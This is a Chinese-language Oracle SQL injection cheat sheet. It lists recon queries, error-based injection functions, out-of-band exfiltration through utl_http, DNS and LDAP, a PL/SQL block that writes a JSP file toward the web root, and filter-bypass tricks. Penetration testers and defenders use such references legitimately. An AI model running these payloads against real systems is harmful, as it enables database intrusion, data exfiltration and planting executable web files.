Oracle 注入速查
========================================

这一页解决什么问题
----------------------------------------
Oracle 的注入面窄但纵深大：默认没有 ``xp_cmdshell`` 这种"一步到命令"的通道，能做什么几乎完全取决于当前 schema 有没有 ``DBA``、以及 ``UTL_HTTP`` 这类包的执行权限。本页按能力组织语句。什么时候查：``v$version`` 或 ``banner`` 有回显，确认是 Oracle 之后。

每类的判据
----------------------------------------
- 取信息：能 ``SELECT`` 且有回显或报错回显；``user_tables``、``all_tables`` 可读即可。
- 读文件：有 ``UTL_FILE`` 执行权限，且知道目录对象或能建目录对象。
- 写文件：有 ``CREATE ANY DIRECTORY`` 或已有目录对象，且 ``UTL_FILE`` 可用。
- 提权：当前用户是 ``SYS``、``SYSTEM`` 或拥有 ``DBA`` 角色，能做 ``GRANT`` 与建 Java 源。
- 绕过：过滤了引号、空格或关键字，需要 ``rawtohex``、``chr`` 之类替换。
- 版本差异：11g 之后网络访问受 ACL 管控，12c 之后部分报错函数被限制。

取信息
----------------------------------------
- ``SELECT banner FROM v$version`` 版本与补丁；所有版本，若有回显。
- ``SELECT banner FROM v$version WHERE rownum=1`` 同上，只取一行，适合窄列回显；所有版本。
- ``select * from v$tablespace`` 表空间列表；所有版本，需相应权限。
- ``select * from user_tables`` 当前 schema 的表；所有版本。
- ``select column_name from user_tab_columns where table_name = 'TABLE_NAME'`` 指定表的列名；所有版本。
- ``select column_name, data_type from user_tab_columns where table_name = 'TABLE_NAME'`` 连类型一起看，判断能不能拼字符串；所有版本。
- ``SELECT * FROM ALL_TABLES`` 当前账号可见的全部表，跨 schema 侦察的第一步；所有版本。
- ``SELECT user FROM dual`` 当前 schema；所有版本，``dual`` 是 Oracle 的必需占位表。
- ``SELECT SYS_CONTEXT('USERENV','CURRENT_USER') FROM dual`` 当前登录用户，与 ``user`` 可能不同；所有版本。
- ``SELECT dbms_xmlgen.getxml(('select user from dual')) FROM dual`` 把查询结果包成 XML，便于一次取出多行；11g 及以后常用。

报错注入
----------------------------------------
- ``utl_inaddr.get_host_name`` 传非法主机名触发解析错误并回显；所有版本，但 11g 之后需网络 ACL。
- ``utl_inaddr.get_host_address`` 同上，另一方向；所有版本，同样受 ACL 限制。
- ``ctxsys.drithsx.sn`` 传非法参数触发错误；多数版本可用，需要该包存在。
- ``ctxsys.CTX_REPORT.TOKEN_TYPE`` 同上，另一入口；多数版本可用。
- ``XMLType`` 用非法 XPath 触发错误；11g/12c 常用，12c 之后部分场景被修。
- ``dbms_xdb_version.checkin`` / ``dbms_xdb_version.makeversioned`` / ``dbms_xdb_version.uncheckout`` 三个版本管理包，参数非法即报错回显；老版本常用。
- ``dbms_utility.sqlid_to_sqlhash`` 参数非法时报错；所有版本。
- ``ordsys.ord_dicom.getmappingxpath`` 参数非法时报错；装了 Oracle Multimedia 的实例可用。

外带（OOB）
----------------------------------------
- ``utl_http.request`` 发起 HTTP 请求，把数据拼进 URL 带出；所有版本，11g 之后受 ACL 管控。
- ``utl_inaddr.get_host_address`` 触发 DNS 解析，把数据拼进域名带出；11g 之后受 ACL 管控。
- ``SYS.DBMS_LDAP.INIT`` 触发 LDAP 连接，数据拼进域名；多数版本可用。
- ``HTTPURITYPE`` 与 ``HTTP_URITYPE.GETCLOB`` 通过 URI 取内容，可读内网服务；9i 起可用。

写文件
----------------------------------------
前提：有 ``CREATE ANY DIRECTORY``（或已有目录对象）与 ``UTL_FILE`` 执行权限。先建目录对象，再用 PL/SQL 块写。

::

    create or replace directory TEST_DIR as '/path/to/dir';
    grant read, write on directory TEST_DIR to system;

    declare
       isto_file utl_file.file_type;
    begin
       isto_file := utl_file.fopen('TEST_DIR', 'test.jsp', 'W');
       utl_file.put_line(isto_file, '<% out.println("test"); %>');
       utl_file.fflush(isto_file);
       utl_file.fclose(isto_file);
    end;

``W`` 是覆盖写，``A`` 是追加。目录对象指向的是数据库服务器本地路径，不是你的机器。写进去的 JSP 能不能执行，取决于该目录是不是 Web 根。

绕过
----------------------------------------
- ``rawtohex`` 把字符串转十六进制，绕开引号与关键字过滤；所有版本。
- ``--`` 行注释，``/**/`` 块注释，注释里可以塞任意内容。
- ``0x00`` ``0x09`` ``0xa`` 到 ``0xd`` ``0x20`` 都可当空白字符；用于空格被挡时。
- ``chr(65)`` 与 ``'A'`` 等价，``chr(65)||chr(66)`` 得 ``AB``；引号被挡时造字符串。
- ``'a'||'oracle' --`` 与 ``SELECT CONCAT('some','string')`` 两种拼接都可用，判断注入点类型时用。

最小自检
----------------------------------------
先跑 ``SELECT user FROM dual`` 与 ``SELECT banner FROM v$version WHERE rownum=1``。前者失败说明注入点没通，后者失败说明当前账号看不到视图——这已经是一条权限情报：拿不到 ``v$`` 的账号通常也拿不到 ``UTL_FILE``。

参考链接
----------------------------------------
- `Oracle: UTL_FILE <https://docs.oracle.com/en/database/oracle/oracle-database/19/arpls/UTL_FILE.html>`_
- `Oracle: DBMS_XMLGEN <https://docs.oracle.com/en/database/oracle/oracle-database/19/arpls/DBMS_XMLGEN.html>`_
- `PayloadsAllTheThings: SQL Injection <https://github.com/swisskyrepo/PayloadsAllTheThings>`_